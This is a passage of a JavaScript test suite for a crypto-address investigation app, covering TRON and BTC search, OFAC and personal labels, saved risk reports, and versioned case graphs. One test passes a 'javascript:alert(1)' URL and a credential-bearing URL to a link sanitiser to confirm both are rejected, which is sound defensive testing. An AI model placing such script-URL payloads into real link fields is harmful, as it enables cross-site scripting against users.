      const response = await app.graphLibrary.GET(new Request('https://wallet.example/api/graphs?q=' + q, { headers: { authorization: 'alice' } }));
      const { graphs } = await response.json();
      const match = graphs[0].match;
      assert.deepEqual(match, { kind: 'node', value: 'annotation:' + checkId, version: 3, chains: [chain], section: 'graph' });
      const params = app.graphFocus.graphLibraryFocusQuery(match);
      const focus = await app.parseGraphLibraryFocus(undefined, undefined, params.get('node'));
      assert.deepEqual(app.graphFocus.graphFocusMatches(app.buildCaseGraph(document), focus, document.annotations), [{ id: match.value, nodes: [] }]);
      assert.deepEqual(app.graphFocus.graphFocusMatches(app.buildCaseGraph(document), focus, []), []);
    }
    assert.equal(await app.parseGraphLibraryFocus(undefined, undefined, 'annotation:bad-id'), undefined);
  }
});

test('workspace search validates TRON and BTC, classifies transaction hashes and always uses the signed-in owner', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const { workspaceSearch, workspaceLinks } = loadApp(db, { historyCalls });
  const hash = 'af'.repeat(32);
  const search = (q, mode = 'auto', owner = 'alice', page = '0') => workspaceSearch.GET(new Request(
    `http://fixture.test/api/workspace-search?${new URLSearchParams({ q, mode, page, owner: 'bob' })}`,
    { headers: owner ? { Authorization: owner } : {} },
  ));
  assert.equal((await search(tron, 'auto', '')).status, 401);
  assert.equal((await search('bad', 'address')).status, 400);
  assert.equal((await search('bad', 'transaction')).status, 400);
  assert.equal((await search(tron, 'auto', 'alice', '-1')).status, 400);
  for (const [query, kind, chain, key] of [
    [`tron:${tron}`, 'address', 'tron', tron],
    [btc, 'address', 'bitcoin', btc],
    [`0x${hash.toUpperCase()}`, 'transaction', null, hash],
    ['  Audit  ', 'case', null, 'Audit'],
  ]) {
    const response = await search(query, 'auto', 'alice', '2');
    assert.equal(response.status, 200);
    assert.match(response.headers.get('Cache-Control'), /private.*no-store/);
    assert.deepEqual(await response.json(), { kind, query: key, chain, results: [], more: false });
    assert.deepEqual(db.searches.at(-1), { p_owner: 'alice', p_kind: kind, p_query: key, p_chain: chain, p_offset: 40 });
  }
  await search(hash, 'case', 'bob');
  assert.equal(db.searches.at(-1).p_kind, 'case');
  assert.equal(db.searches.at(-1).p_owner, 'bob');
  assert.equal(db.searches.length, 5);
  assert.deepEqual(historyCalls, []);
  assert.equal(workspaceLinks.workspaceResultPath({ kind: 'case', id, version: 2, deep_check_id: checkId }, { kind: 'transaction' }),
    `/cases/${id}?version=2#deep-check-${checkId}`);
  assert.equal(workspaceLinks.workspaceResultPath({ kind: 'report', id, chain: 'bitcoin' }, { kind: 'transaction', query: hash }),
    `/risk-reports?report=${id}&chain=bitcoin&tx=${hash}`);
});

test('address history validates TRON and BTC, returns owned matches and does not repeat checks', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  const find = (address, owner = 'alice', page = 0) => app.addressHistory.GET(new Request(
    `https://wallet.example/api/address-history?${new URLSearchParams({ address, page })}`,
    { headers: owner ? { authorization: owner } : {} },
  ));
  for (const [chain, address] of [['tron', tron], ['bitcoin', btc]]) {
    db.mentions.push({ owner_id: 'alice', chain, address, source_type: 'case', source_id: id, version: 2, role: 'path_node', tx_id: 'd'.repeat(64), seen_at: stamp });
    db.mentions.push({ ...db.mentions.at(-1), owner_id: 'bob', version: 1, tx_id: 'e'.repeat(64) });
    const response = await find(address);
    assert.equal(response.status, 200);
    assert.equal(response.headers.get('Cache-Control'), 'private, no-store');
    const { mentions, chain: returnedChain } = await response.json();
    assert.equal(returnedChain, chain);
    assert.deepEqual(mentions.map(hit => [hit.version, hit.tx_id]), [[2, 'd'.repeat(64)]]);
    assert.deepEqual((await (await find(address, 'nobody')).json()).mentions, []);
  }
  assert.equal((await find('bad_address')).status, 400);
  assert.equal((await find(btc, '')).status, 401);
  assert.equal((await find(btc, 'alice', '-1')).status, 400);
  assert.deepEqual(historyCalls, []);
});


test('core 19 (review H1): the address history lists the radar signals from before the move, and a case that cites one opens it read-only', async () => {
  const alert = '3f6c1d2e-8a9b-4c5d-9e0f-1a2b3c4d5e6f', monitor = '6a7b8c9d-0e1f-4a2b-8c3d-4e5f6a7b8c9d', report = '9d8c7b6a-5f4e-4d3c-8b2a-1f0e9d8c7b6a';
  // A row as read_legacy_alerts gives it (20261217030000): the detail of the journal row `legacy.alert` and of its status rows.
  const row = { monitor, alert: { alert, wallet: 'wallet:tron:' + tron, createdAt: '2026-11-20T03:00:00.000Z', status: 'new', revision: 0, case: id, report,
    changes: { risk: { before: 'low', after: 'high', score: 80, previousScore: 20 }, transactions: ['d'.repeat(64)] } },
  history: [{ alert, revision: 1, from: 'new', to: 'closed', reason: 'Checked by hand', changedAt: '2026-11-21T03:00:00.000Z', person: 'not_recorded' }] };
  const calls = [];
  const db = { storageClient: () => ({
    from(table) {
      assert.equal(table, 'core_signals');
      return { select() { return this; }, eq() { return this; }, async maybeSingle() { return { data: null, error: null }; } };
    },
    async rpc(name, args) {
      assert.equal(name, 'read_legacy_alerts');
      calls.push(args);
      const mine = args.p_owner === 'alice' ? [row] : [];
      return { data: mine.filter(item => (args.p_wallet === null || item.alert.wallet === args.p_wallet) && (args.p_alert === null || item.alert.alert === args.p_alert))
        .slice(args.p_offset, args.p_offset + 31), error: null };
    },
  }) };
  const app = loadApp(db);
  const tasks = app.load('app/api/tasks/route');
  const signal = (value, owner = 'alice') => tasks.GET(new Request(`https://wallet.example/api/tasks?signal=${value}`, { headers: { authorization: owner } }));
  const found = await signal(alert);
  assert.equal(found.status, 200);
  assert.equal(found.headers.get('Cache-Control'), 'private, no-store');
  const { legacy } = await found.json();
  assert.deepEqual(legacy, { id: alert, wallet: { chain: 'tron', address: tron }, createdAt: '2026-11-20T03:00:00.000Z', status: 'closed',
    closeReason: 'Checked by hand', caseId: id, reportId: report, risk: { before: 'low', after: 'high', score: 80, previousScore: 20 }, methodology: null,
    transactions: ['d'.repeat(64)], transactionCount: 1, shortenedSha256: null,
    history: [{ revision: 1, from: 'new', to: 'closed', reason: 'Checked by hand', changedAt: '2026-11-21T03:00:00.000Z' }] });
  assert.deepEqual(calls.at(-1), { p_owner: 'alice', p_wallet: null, p_alert: alert, p_offset: 0 });
  assert.equal((await signal(alert, 'bob')).status, 404, 'another owner finds nothing');
  assert.equal((await signal('3f6c1d2e-8a9b-4c5d-9e0f-1a2b3c4d5e60')).status, 404);
  assert.equal((await signal('not-an-id')).status, 400);
  const { legacyLines } = app.load('core/tasks/legacy');
  assert.deepEqual(legacyLines(legacy, 'ru'), ['Изменение риска · низкий → высокий · балл 20 → 80', 'Новых транзакций: 1']);
  // The journal page prints the row the copy wrote and its status rows as text.
  const { detailLines } = app.load('programs/relay/audit/AuditJournal');
  assert.deepEqual(detailLines({ action: 'legacy.alert', detail: JSON.stringify(row.alert) }, 'ru'), ['TRON · ' + tron, 'Состояние при переносе: Новый',
    'Кейс ' + id.slice(0, 8), 'Изменение риска · низкий → высокий · балл 20 → 80', 'Новых транзакций: 1']);
  assert.deepEqual(detailLines({ action: 'legacy.alert_status', detail: JSON.stringify(row.history[0]) }, 'en'), ['State: New → Closed', 'Reason: Checked by hand']);

  const history = (address, owner = 'alice', page = 0) => app.addressHistory.GET(new Request(
    `https://wallet.example/api/address-history?${new URLSearchParams({ source: 'legacy', address, page })}`, { headers: { authorization: owner } }));
  const listed = await history(tron);
  assert.equal(listed.status, 200);
  assert.deepEqual(Object.keys(await listed.clone().json()), ['alerts', 'more']);
  assert.deepEqual((await listed.json()).alerts.map(item => [item.id, item.status]), [[alert, 'closed']]);
  assert.deepEqual(calls.at(-1), { p_owner: 'alice', p_wallet: 'wallet:tron:' + tron, p_alert: null, p_offset: 0 });
  await history(tron, 'alice', 2);
  assert.equal(calls.at(-1).p_offset, 60, 'thirty a page');
  assert.deepEqual((await (await history(tron, 'bob')).json()).alerts, []);
  assert.deepEqual((await (await history(btc)).json()).alerts, []);
  assert.equal(calls.at(-1).p_wallet, 'wallet:btc:' + btc);
  assert.equal((await history('bad_address')).status, 400);
});

test('Entities shows OFAC and owned personal evidence for both chains, including when the same address has both labels', async () => {
  const db = mockDatabase();
  const cases = [['tron', tron, 321], ['bitcoin', btc, 654]];
  const ofacByChain = Object.fromEntries(cases.map(([chain, address, uid]) => [chain, {
    [address]: { uid, name: 'Synthetic OFAC example', aliases:['Historical Name'], programs: ['FIXTURE'] },
  }]));
  const app = loadApp(db, {ofacByChain});
  const get = (params, owner = 'alice') => app.entities.GET(new Request(
    `https://wallet.example/api/entities?${new URLSearchParams(params)}`,
    { headers: owner ? { authorization: owner } : {} },
  ));
  for (const [chain, address, uid] of cases) {
    db.personalLabels.push({id, owner_id:'alice', chain, address, active:true, category:'trusted',
      label:'Internal note', reason:'Synthetic evidence', source:'https://example.test/evidence', updated_at:stamp});
    db.personalLabels.push({...db.personalLabels.at(-1), owner_id:'bob', active:false, label:'Inactive entry'});

    db.personalLabels.push({...db.personalLabels.at(-1), owner_id:'expired', active:true, valid_until:'2001-01-01'});
    assert.equal((await (await get({ address }, 'expired')).json()).rows[0].personal, undefined);
    const result = await get({ address });
    assert.equal(result.status, 200);
    assert.equal(result.headers.get('Cache-Control'), 'private, no-store');
    const [card] = (await result.json()).rows;
    assert.equal(card.chain, chain);
    assert.equal(card.ofac.uid, uid);
    assert.equal(card.ofac.publishDate, '2026-11-29');
    assert.deepEqual(card.ofac.aliases,['Historical Name']);
    for (const name of ['synthetic ofac','HISTORICAL n']) {
      assert.deepEqual((await (await get({chain,name})).json()).rows.map(row=>row.address),[address]);
    }
    assert.deepEqual((await (await get({chain,name:'unrelated'})).json()).rows,[]);
    assert.deepEqual((await (await get({chain,source:'personal',name:'NAL NO'})).json()).rows.map(row=>row.address),[address]);
    assert.deepEqual((await (await get({chain,source:'personal',name:'internal'},'bob')).json()).rows,[]);

    assert.equal(card.personal.updated_at, stamp);
    assert.equal(card.personal.id, id);
    assert.equal(app.entityLinks.ofacRecordUrl(uid), `https://sanctionssearch.ofac.treas.gov/Details.aspx?id=${uid}`);
    assert.equal(app.entityLinks.personalSourceUrl(card.personal.source), 'https://example.test/evidence');
    assert.equal((await (await get({ address }, 'bob')).json()).rows[0].personal, undefined);
    assert.equal((await (await get({ chain, source:'personal' }, 'bob')).json()).rows.length, 0);
    assert.equal((await (await get({ chain, source:'personal' })).json()).rows[0].address, address);
    assert.equal((await (await get({ chain, source:'ofac' })).json()).rows[0].ofac.uid, uid);
  }
  assert.equal((await get({ address:'invalid' })).status, 400);
  assert.equal((await get({ address:tron }, '')).status, 401);
  assert.equal(app.entityLinks.personalSourceUrl('javascript:alert(1)'), undefined);
  assert.equal(app.entityLinks.personalSourceUrl('https://user:pass@example.test/'), undefined);
});


test('service disclosures retain network, provenance and historical role in both search and exact address lookup', async () => {
  const app = loadApp(mockDatabase());
  const get = params => app.entities.GET(new Request('https://wallet.example/api/entities?' + new URLSearchParams(params), {headers:{authorization:'alice'}}));
  for (const [chain, size] of [['tron',2],['bitcoin',3]]) {
    const {rows,more} = await (await get({chain,source:'services',name:'FiNeX'})).json();
    assert.equal(rows.length,size);
    assert.equal(more,false);
    for (const item of rows) {
      assert.equal(item.chain,chain);
      assert.equal(item.disclosure.sourceDate,'2022-12-12');
      assert.match(item.disclosure.sourceUrl,/wallets\.txt#L[0-9]+$/);
      assert.ok(['hot','cold'].includes(item.disclosure.role));
      const [detail] = (await (await get({address:item.address})).json()).rows;
      assert.deepEqual(detail.disclosure,item.disclosure);
      assert.equal(detail.ofac,undefined);
      assert.equal(detail.personal,undefined);
    }
    assert.deepEqual((await (await get({chain,source:'services',name:'binance'})).json()).rows,[]);
  }
});

test('saved risk reports find both networks, match direction on the same hash and return the unchanged owner snapshot', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  const lookup = (params, owner = 'alice') => app.riskReports.GET(new Request(
    `https://wallet.example/api/risk-reports?${new URLSearchParams(params)}`,
    { headers: owner ? { authorization: owner } : {} },
  ));
  for (const [chain, address, reportId] of [['tron', tron, id], ['bitcoin', btc, checkId]]) {
    const evidence = [
      { txId:'a'.repeat(64), direction:'incoming' },
      { txId:'b'.repeat(64), direction:'outgoing' },
      { txId:'c'.repeat(64), direction:'self' },
    ];
    const report = { address, chain, evidence, score: 43, generatedAt: stamp };
    db.reports.push({ id:reportId, owner_id:'alice', chain, address, generated_at:stamp, digest:'stored', report });
    const response = await lookup({ kind:'address', chain, q:address, direction:'incoming' });
    assert.equal(response.status, 200);
    assert.equal(response.headers.get('Cache-Control'), 'private, no-store');
    assert.deepEqual((await response.json()).reports.map(row => row.id), [reportId]);
    const search = { kind:'transaction', chain, q:'A'.repeat(64), direction:'incoming' };
    assert.equal((await (await lookup(search)).json()).reports.length, 1);
    assert.equal((await (await lookup({...search, direction:'outgoing'})).json()).reports.length, 0);
    assert.equal((await (await lookup({...search, q:'C'.repeat(64), direction:'all'})).json()).reports.length, 1);
    assert.equal((await (await lookup(search,'bob')).json()).reports.length, 0);
    const opened = await (await lookup({id:reportId})).json();
    assert.deepEqual(opened.snapshot.report, report);
    assert.equal(opened.snapshot.digest, 'stored');
    assert.deepEqual(app.savedRisk.savedTransactions(opened.snapshot.report, 'incoming', 'A'.repeat(64)), [evidence[0]]);
    assert.equal((await lookup({id:reportId}, 'bob')).status, 404);
    assert.equal((await lookup({id:reportId}, '')).status, 401);
  }
  assert.equal((await lookup({kind:'address',chain:'bitcoin',q:tron})).status, 400);
  assert.deepEqual(historyCalls, []);
});


test('sources of funds use only saved incoming evidence and keep ambiguous BTC separate', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  const hash = 'd'.repeat(64);
  const peer = 'saved-sender';
  const time = Date.parse(stamp);
  const fetchFunds = async (reportId, report) => {
    db.reports.push({ id: reportId, owner_id: 'alice', chain: report.chain, address: report.address, digest: 'stored', report });
    const response = await app.riskReports.GET(new Request(
      `https://wallet.example/api/risk-reports?id=${reportId}`,
      { headers: { authorization: 'alice' } },
    ));
    assert.equal(response.status, 200);
    const { snapshot } = await response.json();
    assert.deepEqual(snapshot.report, report);
    assert.equal(snapshot.digest, 'stored');
    return app.fundSources.savedFundSources(snapshot.report);
  };
  const usdt = { txId: hash, timestamp: time, direction: 'incoming', asset: 'USDT', from: [peer], to: [tron],
    attribution: 'direct', eventIndex: 0, amount: 12, amountUnits: '12000001' };
  const tr = await fetchFunds(id, { chain: 'tron', address: tron, score: 43,
    flags: [{ code: 'OFAC_COUNTERPARTY', evidence: [{ kind: 'ofac', address: peer, uid: 1 }] }],
    counterparties: [{ address: peer, serviceLabels: ['Example service'] }],
    evidence: [usdt, usdt, { ...usdt, eventIndex: 1, amount: 1, amountUnits: '1000000' },
      { txId: 'c'.repeat(64), timestamp: time, direction: 'incoming', asset: 'USDT', from: ['unlabelled'], to: [tron], amount: 7, attribution: 'direct' },
      { ...usdt, txId: 'e'.repeat(64), direction: 'outgoing' }, { ...usdt, from: [tron], direction: 'self' },
    ],
  });
  assert.equal(tr.total, 20000001n);
  assert.deepEqual(tr.groups.map(({ kind, units }) => [kind, units]), [['ofac', 13000001n], ['unlabelled', 7000000n]]);
  assert.deepEqual([...tr.groups[0].rows[0].transactions], [[hash, { units: 13000001n, timestamp: time }]]);

  const incoming = { txId: hash, direction: 'incoming', asset: 'BTC', amount: 0.001,
    from: [peer], to: [btc, 'change'], attribution: 'utxo', transfers: [{ from: peer, to: btc, amount: 0.001 }] };
  const bt = await fetchFunds(checkId, { chain: 'bitcoin', address: btc,
    flags: [], counterparties: [{ address: peer, serviceLabels: ['Example service'] }],
    evidence: [incoming, incoming, { ...incoming, txId: 'e'.repeat(64), from: [peer, 'other-input'] },
      { ...incoming, txId: 'f'.repeat(64), transfers: [] }, { ...incoming, txId: 'a'.repeat(64), direction: 'outgoing' }],
  });
  assert.equal(bt.total, 300000n);
  assert.deepEqual(bt.groups.map(({ kind, units }) => [kind, units]), [['unattributed', 200000n], ['service', 100000n]]);
  assert.equal(bt.groups[0].rows[0].address, null);
  assert.equal(bt.groups[1].rows[0].address, peer);
  assert.deepEqual(app.fundSources.savedFundSources({ chain: 'bitcoin', address: btc }).groups, []);
  assert.deepEqual(historyCalls, []);
});

test('case workspace lays out incoming and outgoing transfers around the root and keeps saved node positions', () => {
  const app = loadApp(mockDatabase());
  const root = 'root';
  const inbound = 'inbound';
  const sinks = Array.from({ length: 20 }, (_, index) => `sink-${index}`);
  const graph = {
    nodes: [root, inbound, ...sinks].map(id => ({ id, type: id === root ? 'address' : 'wallet', x: 0, y: 0 })),
    edges: [
      { source: inbound, target: root, kind: 'transfer' },
      ...sinks.map(target => ({ source: root, target, kind: 'transfer' })),
      { source: sinks[0], target: root, kind: 'transfer' },
    ],
    width: 1000, height: 620,
  };
  const custom = { x: 425, y: 275 };
  const layout = app.layoutCaseGraph(graph, { [root]: custom });
  const map = Object.fromEntries(layout.nodes.map(node => [node.id, node]));
  assert.deepEqual({ x: map[root].x, y: map[root].y }, custom);
  assert.ok(map[inbound].x < map[root].x && sinks.every(id => map[id].x > map[root].x));
  assert.ok(new Set(sinks.map(id => map[id].x)).size > 1);
  assert.equal(new Set(layout.nodes.map(({x,y}) => `${x}:${y}`)).size, layout.nodes.length);
  assert.equal(layout.edges, graph.edges);
});

test('first graph version saves draft wallet positions and attaches the saved report without fetching history', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  const positions = { [`a:${tron}`]: { x: 410, y: 272 }, [`a:${btc}`]: { x: 760, y: 190 }, 'a:absent': { x: 11, y: 22 } };
  const body = { id, title: 'Draft graph', addresses: [tron, btc], graph: { positions, snapshotIds: [checkId] } };
  const create = (body, owner) => send(app.collection.POST, { method: 'POST', body, owner });
  assert.equal((await create({ ...body, title: '' })).status, 400);
  assert.equal((await create({ ...body, addresses: [btc] })).status, 400);
  assert.equal((await create({ ...body, graph: { positions, snapshotIds: [id] } })).status, 404);
  assert.equal(db.versions.length, 0);
  assert.equal((await create(body)).status, 201);
  assert.equal((await create(body)).status, 201);
  assert.equal(db.versions.length, 1);

  const { document, version } = await (await send(app.detail.GET)).json();
  assert.equal(version, 1);
  assert.deepEqual(document.positions, { [`a:${tron}`]: positions[`a:${tron}`], [`a:${btc}`]: positions[`a:${btc}`] });
  assert.deepEqual(document.addresses.map(({ address }) => address), [tron, btc]);
  assert.equal(document.snapshots[0].id, checkId);
  assert.ok(app.buildCaseGraph(document).edges.length > 0);
  assert.deepEqual(historyCalls, []);
});

test('an existing case can save newly loaded graph evidence without rechecking or changing its earlier version', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  assert.equal((await send(app.collection.POST, { method: 'POST', body: { id, title: 'Existing' } })).status, 201);
  const edit = { baseVersion: 1, title: 'Existing', notes: '', addresses: [tron, btc],
    positions: { [`a:${btc}`]: { x: 420, y: 200 } }, snapshotIds: [checkId] };
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...edit, addresses: [btc] } })).status, 400);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: edit, owner: 'bob' })).status, 404);
  const response = await send(app.detail.PUT, { method: 'PUT', body: edit });
  assert.equal(response.status, 200);
  const view = await response.json();
  assert.equal(view.version, 2);
  assert.equal(view.document.snapshots[0].id, checkId);
  assert.deepEqual(view.document.positions, edit.positions);
  const previous = await (await send(app.detail.GET, { version: 1 })).json();
  assert.deepEqual(previous.document.snapshots, []);
  assert.deepEqual(historyCalls, []);
});

test('case connection colors belong to a directed transfer and reopen, merge and clear without changing the snapshot', async () => {
  for (const [chain, address, peer, asset] of [['tron', tron, party, 'USDT'], ['bitcoin', btc, '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', 'BTC']]) {
    const key = [asset, 'a:' + address, 'a:' + peer].join('|');
    const reverse = [asset, 'a:' + peer, 'a:' + address].join('|');
    const missing = [asset, 'a:' + peer, 'a:' + peer].join('|');
    const evidence = [[address,peer], [peer,address]].map(([from,to],i) => ({txId: String(i).repeat(64), asset, amount: 1,
      timestamp: Date.parse(stamp), from: [from], to: [to], attribution: asset === 'BTC' ? 'utxo' : 'direct', transfers: [{from,to,amount:1}]}));
    const report = { id:checkId, address, chain, generatedAt:stamp, level:'low', flags:[], evidence,
      counterparties:[{address:peer, inUsdt:1, outUsdt:1, btcIn:1, btcOut:1, flags:[]}] };
    const calls = [];
    const app = loadApp(mockDatabase(), {historyCalls:calls, checkReports:{[checkId]:report}});
    const base = {title:'Connection marks', notes:'', addresses:[address], positions:{}};
    const create = await send(app.collection.POST, {method:'POST', body:{...base,id,graph:{positions:{},snapshotIds:[checkId]}}});
    assert.equal(create.status,201);
    const change = (baseVersion, connectionColors, owner) => send(app.detail.PUT,{method:'PUT',owner,body:{...base,baseVersion,connectionColors}});
    assert.equal((await change(1,{[key]:'red'})).status,400);
    assert.equal((await change(1,{[key]:'#AD94FF'},'bob')).status,404);
    const edited = await (await change(1,{[key]:'#AD94FF',[missing]:'#ffffff'})).json();
    const first = (await (await send(app.detail.GET,{version:1})).json()).document;
    assert.deepEqual(edited.document.connectionColors,{[key]:'#ad94ff'});
    assert.deepEqual(edited.document.snapshots,first.snapshots);
    assert.equal(first.connectionColors,undefined);
    const merge = app.draftMerge.mergeCaseDraft(first, edited.document, {...first,connectionColors:{[reverse]:'#86db84'}}, {});
    assert.equal(merge.conflicts.length,0);
    assert.deepEqual(merge.document.connectionColors,{[key]:'#ad94ff',[reverse]:'#86db84'});
    const conflicts = app.draftMerge.mergeCaseDraft(first,edited.document,{...first,connectionColors:{[key]:'#62d6c2'}}, {});
    assert.equal(conflicts.conflicts[0].field,'connectionColor');
    const removed = app.draftMerge.mergeCaseDraft(first,edited.document,{...first,snapshots:[]}, {});
    assert.equal(removed.conflicts[0].field,'missingConnection');
    const changes = app.versionChanges.compareCaseVersions(first,edited.document,'en');
    assert.deepEqual(changes.map(change=>change.group),['connectionColor']);
    const cleared = app.draftMerge.mergeCaseDraft(edited.document, {...edited.document,connectionColors:{}}, {...edited.document,notes:'remote note'}, {});
    assert.deepEqual(cleared.document.connectionColors,{});
    assert.equal(cleared.document.notes,'remote note');
    assert.deepEqual((await (await change(2,undefined)).json()).document.connectionColors,edited.document.connectionColors);
    assert.equal((await (await change(3,{})).json()).document.connectionColors,undefined);
    assert.deepEqual((await (await send(app.detail.GET,{version:2})).json()).document.connectionColors,{[key]:'#ad94ff'});
    assert.deepEqual(calls,[]);
  }
});

test('case node labels, notes, pins and hidden state reopen for both networks without removing evidence', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  const tronNode = `a:${tron}`;
  const btcNode = `a:${btc}`;
  const note = 'Review supporting transfers';
  const base = { title: 'Annotated case', notes: '', addresses: [tron, btc], positions: { [tronNode]: { x: 125, y: 170 } } };
  const graph = { positions: base.positions, snapshotIds: [checkId],
    nodeViews: { [tronNode]: { label: ' TRON treasury ', note, pinned: true }, [btcNode]: { label: 'BTC custody', hidden: true, note: 'BTC source' }, 'a:unrelated': { label: 'Prune me' } } };
  assert.equal((await send(app.collection.POST, { method: 'POST', body: { id, ...base, graph } })).status, 201);
  const reopened = loadApp(db);
  const first = await (await send(reopened.detail.GET)).json();
  assert.deepEqual(first.document.nodeViews, { [tronNode]: { label: 'TRON treasury', note, pinned: true },
    [btcNode]: { label: 'BTC custody', note: 'BTC source', hidden: true } });
  assert.deepEqual(first.document.positions[tronNode], base.positions[tronNode]);
  assert.ok(reopened.buildCaseGraph(first.document).nodes.some(node => node.id === btcNode));
  assert.ok(reopened.buildCaseGraph(first.document).edges[0].transactions.length);
  const changed = await send(reopened.detail.PUT, { method: 'PUT', body: {
    ...base, baseVersion: 1, nodeViews: { [btcNode]: { label: '', pinned: true, hidden: false }, [tronNode]: { label: 'Updated label', hidden: false, note: '  changed  ' } },
  } });
  assert.equal(changed.status, 200);
  const latest = await changed.json();
  assert.deepEqual(latest.document.nodeViews[tronNode], { label: 'Updated label', note: 'changed' });
  assert.deepEqual(latest.document.nodeViews[btcNode], { pinned: true });
  assert.ok(Number.isFinite(latest.document.positions[btcNode].x));
  assert.deepEqual((await (await send(reopened.detail.GET, { version: 1 })).json()).document.nodeViews, first.document.nodeViews);
  assert.equal((await send(reopened.detail.PUT, { method: 'PUT', owner: 'bob', body: { ...base, baseVersion: 2 } })).status, 404);
  assert.deepEqual(historyCalls, []);
});

test('remembered views are validated and versioned while dossier evidence and legacy case updates are preserved', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const renderer = await import('@react-pdf/renderer');
  const app = loadApp(db, { historyCalls, renderer });
  const { captureCaseGraphView, captureGraphCamera, restoreGraphCamera, activeViewFilter, caseGraphViewsEqual } = app.graphView;
  const camera = captureGraphCamera({ x: 470, y: 92 }, 0.8, 800, 400);
  assert.deepEqual(restoreGraphCamera(camera, 320, 420), { zoom: 0.8, pan: { x: 230, y: 102 } });
  const point = Date.parse('2026-12-01T00:00:00Z');
  const filter = { asset: 'BTC', minimum: 11n, from: point, until: point + 86400000 };
  const firstView = captureCaseGraphView(camera, 'out', true, filter, new Set([`a:${btc}`]));
  assert.equal(firstView.labels, undefined);
  assert.equal(firstView.hiddenConnections, undefined);
  assert.equal(firstView.transfer.minimum, '0.00000011');
  assert.deepEqual(activeViewFilter(firstView), filter);
  const distantOverview = {...firstView, zoom:0.0001};
  assert.deepEqual(app.graphView.caseGraphView.parse(distantOverview), distantOverview);
  assert.equal(app.graphView.caseGraphView.safeParse({...firstView, zoom:0}).success,false);
  assert.equal(caseGraphViewsEqual(firstView, { ...firstView, center: { y: camera.center.y, x: camera.center.x } }), true);
  const base = { title: 'Remembered analysis', notes: '', addresses: [tron, btc], positions: {} };
  const create = view => send(app.collection.POST, { method: 'POST', body: { ...base, id,
    graph: { positions: {}, snapshotIds: [checkId], graphView: view } } });
  assert.equal((await create({ ...firstView, zoom: 100 })).status, 400);
  assert.equal((await create({ ...firstView, transfer: { ...firstView.transfer, through: '2026-11-30' } })).status, 400);
  assert.equal((await create({ ...firstView, labels:{ names:'other', scores:true, amounts:'hide' } })).status,400);
  const key = `USDT|a:${tron}|a:${party}`;
  assert.equal((await create({...firstView, hiddenConnections:[key,key]})).status,400);
  assert.equal((await create({...firstView, hiddenConnections:['invalid']})).status,400);
  assert.equal((await create(firstView)).status, 201);
  const secondView = captureCaseGraphView({ center: { x: 245, y: -15 }, zoom: camera.zoom },
    'out', false, filter, new Set([`a:${btc}`]), undefined, true, { names:'full', scores:false, networks:false, activity:false, categoryIcons:false, amounts:'show' }, new Set([key]));
  // An explicit full graph is distinct from the ranked view in older versions.
  secondView.flowPreview = false;
  assert.equal(caseGraphViewsEqual(firstView, { ...firstView, flowPreview: false }), false);
  assert.equal(caseGraphViewsEqual({ ...firstView, flowPreview: true }, { ...firstView, flowPreview: false }), false);
  assert.deepEqual(secondView.hiddenConnections, [key]);
  assert.deepEqual(secondView.labels, {names:'full', scores:false, networks:false, activity:false, categoryIcons:false, amounts:'show'});

  assert.equal(secondView.individualTransfers, true);
  assert.equal(firstView.individualTransfers, undefined);
  const edit = (version, view, owner) => send(app.detail.PUT, { method: 'PUT', owner, body: { ...base, baseVersion: version, graphView: view } });
  assert.equal((await edit(1, secondView, 'bob')).status, 404);
  assert.equal((await edit(1, secondView)).status, 200);
  assert.equal((await edit(2, undefined)).status, 200);
  assert.deepEqual((await (await send(app.detail.GET)).json()).document.graphView, secondView);
  assert.equal((await edit(3, null)).status, 200);
  assert.equal((await (await send(app.detail.GET)).json()).document.graphView, undefined);
  const old = await (await send(app.detail.GET, { version: 1 })).json();
  assert.deepEqual(old.document.graphView, firstView);
  const dossier = await (await app.dossier.GET(new Request(`https://wallet.example/api/cases/${id}/dossier?version=1&format=json`,
    { headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) })).json();
  assert.deepEqual(dossier.graphView, firstView);
  assert.ok(dossier.graph.edges.some(edge => edge.transactions?.length));
  assert.equal((await app.graphImport.parseGraphImport(JSON.stringify(dossier))).document.graphView.transfer.minimum, '0.00000011');
  const local = { ...old.document, graphView: null };
  const saved = { ...old.document, graphView: secondView };
  const merge = app.draftMerge.mergeCaseDraft(old.document, local, saved, { graphView: 'local' });
  assert.equal(merge.conflicts[0].field, 'graphView');
  assert.equal(merge.document.graphView, null);
  // A view of an older version may still say to hide the alert badges, which C2 removed: it saves without that key.
  assert.equal((await edit(4, { ...firstView, labels: { ...app.graphView.defaultGraphLabels, monitoring: false } })).status, 200);
  assert.deepEqual((await (await send(app.detail.GET)).json()).document.graphView.labels, app.graphView.defaultGraphLabels);
  assert.deepEqual(historyCalls, []);
});

test('free graph annotations are validated, versioned, exported and imported independently of wallet evidence', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const renderer = await import('@react-pdf/renderer');
  const app = loadApp(db, { historyCalls, renderer });
  const first = { id: checkId, text: 'Start of the path', x: -58, y: 36 };
  const second = { id, text: '=Search on BTC next', x: 212, y: 230,
    transfer: { asset: 'BTC', from: btc, to: '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', txId: '4'.repeat(64) } };
  const base = { title: 'Annotation check', notes: '', addresses: [tron, btc], positions: {} };
  const create = annotations => send(app.collection.POST, { method: 'POST', body: { ...base, id,
    graph: { positions: {}, snapshotIds: [], annotations } } });
  assert.equal((await create([first, first])).status, 400);
  assert.equal((await create([{ ...second, transfer: { ...second.transfer, txId: 'invalid' } }])).status, 400);
  assert.equal((await create([{ ...first, x: -20_001 }])).status, 400);
  assert.equal((await create([{ ...first, text: ' '.repeat(4) }])).status, 400);
  assert.equal((await create([first, second])).status, 201);
  const edit = (baseVersion, annotations, owner) => send(app.detail.PUT,
